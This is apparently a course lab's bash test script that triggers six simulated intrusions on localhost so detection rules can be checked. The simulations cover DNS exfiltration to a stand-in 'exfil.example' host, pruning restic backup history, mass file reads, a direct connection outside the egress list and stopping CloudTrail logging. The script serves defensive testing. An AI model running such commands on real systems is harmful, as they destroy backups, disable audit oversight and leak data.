#!/usr/bin/env bash
# tests.sh (LAB ONLY): one test action per use case. Writes the start time to col/test-start for check.py.
set -u
L=/home/student/labs/cybersecurity_engineering/p5v2; date +%s > $L/col/test-start; sleep 1
# UC1 admin SSH login from an address that isn't the bastion (bastion = 127.0.0.9; this is 127.0.0.77)
ssh -q -i $L/keys/admin -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -b 127.0.0.77 vetadmin@127.0.0.1 true
# UC2 backup history deleted outside the schedule
RESTIC_PASSWORD=lab-only-restic restic -q -r $L/repo forget --keep-last 1 --prune >/dev/null 2>&1
# UC3 one account reads every share folder within a minute
runuser -u alice -- sh -c 'for d in records treatment invoices marketing exports; do cat /srv/lab-share/$d/*.txt >/dev/null; done'
# UC4 data encoded in DNS queries (hex labels under a domain nobody uses here)
for c in 6578616d706c65 7669652d646174 612d6c65616b2d 6c61622d6f6e6c; do runuser -u vetsvc -- dig +short +tries=1 +time=1 @127.0.0.2 $c.exfil.example >/dev/null; done
# UC5 service account connects outside the egress allow-list (198.51.100.10 is a documentation address; --noproxy = a direct socket, as malware would use)
runuser -u vetsvc -- curl --noproxy "*" -s -m 2 -o /dev/null https://198.51.100.10/ ; true
# UC6 cloud audit logging turned off
python3 - <<P
import boto3
kw=dict(endpoint_url="http://127.0.0.1:4566",region_name="eu-west-2",aws_access_key_id="AKIDLABEXAMPLE0001",aws_secret_access_key="lab")
s3=boto3.client("s3",**kw); ct=boto3.client("cloudtrail",**kw)
for setup in (lambda: s3.create_bucket(Bucket="examplevet-trail",CreateBucketConfiguration={"LocationConstraint":"eu-west-2"}),
              lambda: ct.create_trail(Name="examplevet-audit",S3BucketName="examplevet-trail")):
    try: setup()
    except Exception: pass          # already exists: fine, but each step on its own (one failure mustn't skip the next)
ct.start_logging(Name="examplevet-audit"); ct.stop_logging(Name="examplevet-audit")
P
sleep 2; echo "tests done"
